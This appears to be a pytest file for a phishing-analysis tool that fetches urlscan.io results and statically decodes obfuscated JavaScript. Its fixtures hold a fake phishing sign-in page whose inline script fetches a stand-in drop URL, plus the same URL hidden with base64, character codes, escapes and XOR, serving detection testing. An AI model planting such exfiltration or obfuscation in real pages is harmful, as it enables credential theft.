"""v1.1.34: urlscan_result + safe static decoder."""

from __future__ import annotations

import base64
import hashlib
import json

import pytest

import budget
import decode
from conftest import FakeTor, make_response
from service import StealthService
from test_safety_phase1 import FAKE_KEYS, TARGET_DOMAIN, TARGET_IP, assert_no_secrets

UUID = "01a23493-69dc-7349-8ef7-67d05ebf7081"
EXFIL = "https://collect.drop-site.example/p.php"
ENC = base64.b64encode(EXFIL.encode()).decode()
MAIN = (f'<html><head><title>Sign in</title></head><body><form><input type="password" name="pw"></form>'
        f'<script>var u = atob("{ENC}"); fetch(u);</script>'
        f'<script src="https://{TARGET_DOMAIN}/kit.js"></script></body></html>').encode()
SCRIPT = ("var k=[" + ",".join(str(ord(c) ^ 0x2a) for c in "https://panel.drop-site.example/x")
          + "].map(function(x){return String.fromCharCode(x^0x2a)}).join('');").encode()
LIB = b"/* jquery */"
H_MAIN, H_SCRIPT, H_LIB = (hashlib.sha256(b).hexdigest() for b in (MAIN, SCRIPT, LIB))

RESULT = {
    "task": {"time": "2026-12-01T10:00:00Z", "url": f"https://{TARGET_DOMAIN}/", "visibility": "public"},
    "page": {"url": f"https://{TARGET_DOMAIN}/", "domain": TARGET_DOMAIN, "apexDomain": TARGET_DOMAIN, "ip": TARGET_IP,
             "asn": "AS64500", "title": "Sign in", "status": "200"},
    "verdicts": {"overall": {"score": 100, "malicious": True, "categories": ["phishing"], "brands": ["ExampleBank"]},
                 "engines": {"maliciousTotal": 1}, "community": {"votesMalicious": 0}},
    "lists": {"domains": [TARGET_DOMAIN, "code.jquery.com"], "ips": [TARGET_IP], "linkDomains": ["help.example"],
              "urls": [f"https://{TARGET_DOMAIN}/"], "certificates": [], "hashes": [H_MAIN]},
    "data": {"requests": [
        {"request": {"type": "Document", "request": {"url": f"https://{TARGET_DOMAIN}/", "method": "GET"}},
         "response": {"hash": H_MAIN, "size": len(MAIN), "response": {"status": 200, "mimeType": "text/html",
                                                                       "remoteIPAddress": TARGET_IP}},
         "requests": [{"request": {"url": f"http://{TARGET_DOMAIN}/"}}]},
        {"request": {"type": "Script", "request": {"url": f"https://{TARGET_DOMAIN}/kit.js"}},
         "response": {"hash": H_SCRIPT, "size": len(SCRIPT), "response": {"status": 200}}},
        {"request": {"type": "Script", "request": {"url": "https://code.jquery.com/jquery.min.js"}},
         "response": {"hash": H_LIB, "size": len(LIB), "response": {"status": 200}}}],
        "inputTypes": ["password"], "inputNames": ["pw"], "links": [], "console": []},
    "meta": {"processors": {"wappa": {"data": [{"app": "jQuery"}]}}},
}


@pytest.fixture
def svc(isolated_env, monkeypatch):  # noqa: ANN001
    for k, v in FAKE_KEYS.items():
        monkeypatch.setenv(k, v)
    budget._reset_for_tests()
    return StealthService(tor_engine=FakeTor(up=True), load_keystore=False)


def responder(m, url, kw):  # noqa: ANN001
    if "/api/v1/result/" in url:
        return make_response(url, 200, RESULT)
    if "/dom/" in url:
        return make_response(url, 200, MAIN, content_type="text/plain")
    for h, body in ((H_MAIN, MAIN), (H_SCRIPT, SCRIPT), (H_LIB, LIB)):
        if f"/responses/{h}/" in url:
            return make_response(url, 200, body, content_type="text/plain")
    return make_response(url, 404, {})


class TestDecoder:
    URL = "https://collect.drop-site.example/p.php"

    def test_methods(self) -> None:
        esc = "".join(r"\x%02x" % ord(c) for c in self.URL)
        js = "\n".join([
            'a=atob("%s");' % base64.b64encode(self.URL.encode()).decode(),
            "b=String.fromCharCode(%s);" % ",".join(str(ord(c)) for c in self.URL),
            'c="%s";' % esc,
            "d=[%s].map(x=>x^0x2a);" % ",".join(str(ord(c) ^ 0x2a) for c in self.URL),
            'e=atob("%s");' % base64.b64encode(bytes(ord(c) ^ 7 for c in self.URL)).decode(),
        ])
        got = {r["method"]: r for r in decode.public_view(decode.decode_payloads(js))}
        assert set(got) == {"base64", "fromcharcode", "escapes", "xor_array", "xor_bruteforce"}
        assert all(r["decoded"] == self.URL for r in got.values())
        assert got["xor_array"]["key"] == 0x2A and got["xor_bruteforce"]["key"] == 7
        assert all("_full" not in r for r in got.values())

    def test_nested_and_noise(self) -> None:
        inner = base64.b64encode(self.URL.encode()).decode()
        outer = base64.b64encode(f"location=atob('{inner}')".encode()).decode()
        got = decode.decode_payloads(f'x=atob("{outer}"); y=atob("aGVsbG8="); z=[1,2,3];')
        assert [r["method"] for r in got] == ["base64", "base64>base64"] and got[1]["decoded"] == self.URL

    def test_binary_and_garbage_ignored(self) -> None:
        blob = base64.b64encode(bytes(range(256))).decode()
        assert decode.decode_payloads(f'q=atob("{blob}"); w="{"A" * 30}";') == []


class TestUrlscanResult:
    def test_full_analysis(self, netjail, svc) -> None:  # noqa: ANN001
        netjail.responder = responder
        out = svc.urlscan_result(f"https://urlscan.io/result/{UUID}/")
        assert not out.get("error") and out["target"] == UUID
        d = out["results"]["urlscan"]["data"]
        assert d["verdict"]["malicious"] is True and d["redirect_chain"] == [f"http://{TARGET_DOMAIN}/"]
        assert d["common_library_scripts_skipped"] == 1 and d["scripts_analyzed"] == 1
        assert not any(H_LIB in c.url for c in netjail.calls)
        assert all("urlscan.io" in c.host for c in netjail.calls)  # never the site itself
        main = next(a for a in d["analysis"] if a["source"] == "main document")
        assert main["fingerprints"]["title"] == "Sign in"
        ents = {(e["type"], e["value"]): e for e in out["entities"]}
        assert ents[("url", EXFIL)]["extracted_from"] == "decoded_inline_payload"
        assert ents[("domain", "panel.drop-site.example")]["extracted_from"] == "decoded_inline_payload"
        assert ("domain", "help.example") in ents and ("domain", TARGET_DOMAIN) in ents
        assert out["entities"][0].get("extracted_from") == "decoded_inline_payload"
        w = " ".join(out["warnings"])
        assert "password field" in w and "malicious" in w and "decoded statically" in w
        assert_no_secrets(json.dumps(out))

    def test_cached_second_call(self, netjail, svc) -> None:  # noqa: ANN001
        netjail.responder = responder
        svc.urlscan_result(UUID)
        n = len(netjail.calls)
        again = svc.urlscan_result(UUID)
        assert len(netjail.calls) == n and again["results"]["urlscan"]["cached_at"]

    def test_no_dom_no_scripts(self, netjail, svc) -> None:  # noqa: ANN001
        netjail.responder = responder
        out = svc.urlscan_result(UUID, dom=False, scripts=False)
        assert [a["source"] for a in out["results"]["urlscan"]["data"]["analysis"]] == ["main document"]
        assert not any("/dom/" in c.url or H_SCRIPT in c.url for c in netjail.calls)

    def test_errors(self, netjail, svc, monkeypatch) -> None:  # noqa: ANN001
        assert "uuid" in svc.urlscan_result("not-a-uuid")["error"]
        netjail.responder = lambda m, url, kw: make_response(url, 404, {})
        assert "scan_not_found" in svc.urlscan_result(UUID)["error"]
        for k in FAKE_KEYS:
            monkeypatch.delenv(k, raising=False)
        bare = StealthService(tor_engine=FakeTor(up=True), load_keystore=False)
        assert bare.urlscan_result(UUID)["error"] == "missing_api_key"
